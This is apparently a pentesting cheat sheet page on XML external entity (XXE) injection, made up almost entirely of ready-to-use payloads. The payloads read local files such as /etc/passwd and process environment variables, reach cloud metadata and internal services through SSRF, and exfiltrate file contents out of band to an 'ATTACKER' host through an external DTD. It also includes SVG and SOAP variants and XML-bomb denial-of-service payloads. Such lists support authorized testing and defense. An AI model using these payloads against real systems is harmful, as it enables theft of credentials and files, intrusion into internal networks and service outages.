---
title: "XXE Injection Cheat Sheet: File Reads, SSRF and Blind Payloads"
description: >-
  XML external entity payloads for local file reads, SSRF, blind callbacks, external DTDs and XML processing in different application contexts.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# XXE

## XXE — Entity Resolution & External Resources

{% hint style="info" %}
**What is XXE?**

XML External Entity injection happens when an XML parser resolves attacker-influenced external entities. The parser may read local resources or send network requests while processing a document. DTD loading, entity expansion, XInclude, and other resource-loading features are separate settings; one enabled feature does not imply the others are enabled.
{% endhint %}

<details open>

<summary>File Retrieval</summary>

{% code title="Read /etc/passwd" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>
```
{% endcode %}

{% code title="Read hostname" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><data>&xxe;</data>
```
{% endcode %}

{% code title="Read environment variables" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]><data>&xxe;</data>
```
{% endcode %}

{% code title="Windows" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><data>&xxe;</data>
```
{% endcode %}

{% code title="PHP" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><data>&xxe;</data>
```
{% endcode %}

</details>

<details open>

<summary>SSRF via XXE</summary>

{% code title="AWS metadata via XXE" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><data>&xxe;</data>
```
{% endcode %}

{% code title="Internal port scan" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:8080/">]><data>&xxe;</data>
```
{% endcode %}

{% code title="Access internal services" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://internal-host/admin">]><data>&xxe;</data>
```
{% endcode %}

</details>

<details open>

<summary>Blind XXE (OOB)</summary>

{% code title="External DTD for OOB exfil" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % dtd SYSTEM "http://ATTACKER/evil.dtd">%dtd;]><data>&send;</data>
```
{% endcode %}

{% code title="evil.dtd content for OOB exfil" overflow="wrap" %}
```text
<!-- evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER/?d=%file;'>">
%eval;
%exfil;
```
{% endcode %}

{% code title="Blind detection (HTTP callback)" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://ATTACKER/canary">%xxe;]><data>test</data>
```
{% endcode %}

{% code title="OOB with parameter entity" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/hostname"><!ENTITY % dtd SYSTEM "http://ATTACKER/evil.dtd">%dtd;]><data>&send;</data>
```
{% endcode %}

</details>

<details open>

<summary>XXE in Different Contexts</summary>

{% code title="XXE via SVG upload" overflow="wrap" %}
```html
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="file:///etc/hostname"/></svg>
```
{% endcode %}

{% code title="XXE via Content-Type change" overflow="wrap" %}
```http
Content-Type: text/xml

<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>
```
{% endcode %}

{% code title="XXE in SOAP request" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><soap:Envelope xmlns:soap="..."><soap:Body><data>&xxe;</data></soap:Body></soap:Envelope>
```
{% endcode %}

</details>

<details open>

<summary>Denial of Service</summary>

{% code title="Billion laughs (XML bomb) — use responsibly" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">]><data>&lol3;</data>
```
{% endcode %}

{% code title="Read infinite random data" overflow="wrap" %}
```xml
<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "/dev/urandom">]><data>&xxe;</data>
```
{% endcode %}

</details>
